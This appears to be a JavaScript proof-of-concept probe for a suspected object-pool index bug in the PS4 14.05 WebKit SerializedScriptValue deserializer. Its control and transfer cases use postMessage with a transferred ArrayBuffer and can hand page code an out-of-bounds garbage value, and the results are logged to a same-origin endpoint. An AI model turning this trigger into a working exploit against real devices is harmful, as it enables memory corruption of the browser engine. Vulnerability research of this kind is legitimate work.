/* PS4 14.05 probe: object-pool index shift in SerializedScriptValue.
 *
 * Claim under test, from Sony's 14.05 source
 * (Source/WebCore/bindings/js/SerializedScriptValue.cpp):
 *
 *   - the serializer fills m_objectPoolMap with the transfer list BEFORE it
 *     serializes the graph (fillTransferMap in the constructor), so a
 *     transferred ArrayBuffer takes map slot 0, 1, ...;
 *   - every new reachable object is then added with index = map.size(), so
 *     all pool indexes are shifted up by the transfer list length;
 *   - the deserializer builds m_objectPool only from the objects it reads,
 *     and a transferred ArrayBuffer is not put in that pool
 *     (case ArrayBufferTransferTag returns the wrapper and adds nothing);
 *   - case ObjectReferenceTag then does m_objectPool.at(index) with no bounds
 *     check against m_objectPool.size().
 *
 * Predictions with the same object twice in one message:
 *   no transfer list  -> msg[0] === msg[1]                (control)
 *   one transfer      -> index is one too high: msg[1] is the next pool
 *                        entry (a wrong object) or, when the index runs past
 *                        the pool, whatever memory follows it.
 *
 * Every case runs in its own fresh iframe. Nothing here writes memory; it
 * only reads what the engine hands back. Case C can hand a garbage JSValue to
 * page code, so the browser may die in that case.
 */
var SSV_CASES = [
  { id: "A-control-3", transfer: 0, shape: 3 },
  { id: "B-transfer-3", transfer: 1, shape: 3 },
  { id: "C-control-2", transfer: 0, shape: 2 },
  { id: "D-transfer-2", transfer: 1, shape: 2 }
];

var SSV_CASE_MS = 5000;

function ssvUaTag() {
  var m = navigator.userAgent.match(/PlayStation 4\/([\d.]+)/);
  return m ? "fw=" + m[1] : "desktop";
}

function ssvSend(text) {
  try {
    var body = "probe " + text;
    if (navigator.sendBeacon) navigator.sendBeacon("/t", body);
    else {
      var x = new XMLHttpRequest();
      x.open("POST", "/t", false);
      x.send(body);
    }
  } catch (e) {}
}

function ssvPayload(shape) {
  if (shape === 3) {
    var x = { tag: "X" };
    var y = { tag: "Y" };
    return [x, y, x];
  }
  var only = { tag: "X" };
  return [only, only];
}

function ssvRun(onlyIds)
{
  var out = document.getElementById("ssvout");
  var list = SSV_CASES.filter(function (c) {
    return !onlyIds || onlyIds.indexOf(c.id) >= 0;
  });
  out.textContent = "";
  var badge = document.getElementById("ssvbadge");
  badge.className = "badge b-unv";
  badge.textContent = "RUNNING " + list.length + " CASES";

  function line(text) {
    out.textContent += text + "\n";
  }

  function finish() {
    line("all cases done");
    document.getElementById("ssvbadge").className = "badge b-ok";
    document.getElementById("ssvbadge").textContent = "RUN DONE";
  }

  function runCase(i) {
    if (i >= list.length) { finish(); return; }
    var c = list[i];
    var frame = document.createElement("iframe");
    frame.style.cssText = "position:absolute;left:-9999px;top:0;width:320px;height:200px;border:0";
    frame.src = "ssv_echo_1405.html";

    var settled = false;
    var timer = setTimeout(function () {
      if (settled) return;
      settled = true;
      report(c, { err: "timeout" });
      cleanup();
    }, SSV_CASE_MS);

    function onMessage(ev) {
      if (ev.source !== frame.contentWindow) return;
      if (!ev.data || ev.data.ssv !== "ready" || settled) return;
      settled = true;
      clearTimeout(timer);

      var value = ssvPayload(c.shape);
      var transfer = [];
      var extra = "";
      if (c.transfer) {
        var ab = new ArrayBuffer(16);
        transfer.push(ab);
        extra = " transferBytes=" + ab.byteLength;
      }
      try {
        frame.contentWindow.postMessage({ ssv: "probe", id: c.id, value: value },
          "*", transfer);
        line(c.id + ": sent, transfer list length " + transfer.length + extra);
      } catch (e) {
        report(c, { err: "send:" + (e && e.name) + ":" + (e && e.message) });
        cleanup();
      }
    }

    function onReply(ev) {
      if (ev.source !== frame.contentWindow) return;
      if (!ev.data || ev.data.ssv !== "report") return;
      report(c, ev.data.rep);
      cleanup();
    }

    function cleanup() {
      window.removeEventListener("message", onMessage, true);
      window.removeEventListener("message", onReply, true);
      setTimeout(function () {
        if (frame.parentNode) frame.parentNode.removeChild(frame);
        runCase(i + 1);
      }, 60);
    }

    window.addEventListener("message", onMessage, true);
    window.addEventListener("message", onReply, true);
    document.body.appendChild(frame);
    line(c.id + ": iframe started");
  }

  function report(c, rep) {
    var text = "ssv case=" + c.id + " transfer=" + c.transfer +
      " eq01=" + (rep.eq01 ? 1 : 0) +
      " eq02=" + (rep.eq02 ? 1 : 0) +
      " eq12=" + (rep.eq12 ? 1 : 0) +
      " t0=" + (rep.t0 || "-") + " t1=" + (rep.t1 || "-") + " t2=" + (rep.t2 || "-") +
      (rep.err ? " err=" + rep.err : "");
    line(text + " " + ssvUaTag());
    ssvSend(text + " " + ssvUaTag());
  }

  ssvSend("ssv START cases=" + list.length + " ids=" + list.map(function (c) { return c.id; }).join(",") + " " + ssvUaTag());
  runCase(0);
}

/* Cases A and B only. No out-of-range index is sent, so this run should not
   hand page code a value the engine never made. */
function ssvRunAB() {
  ssvRun(["A-control-3", "B-transfer-3"]);
}
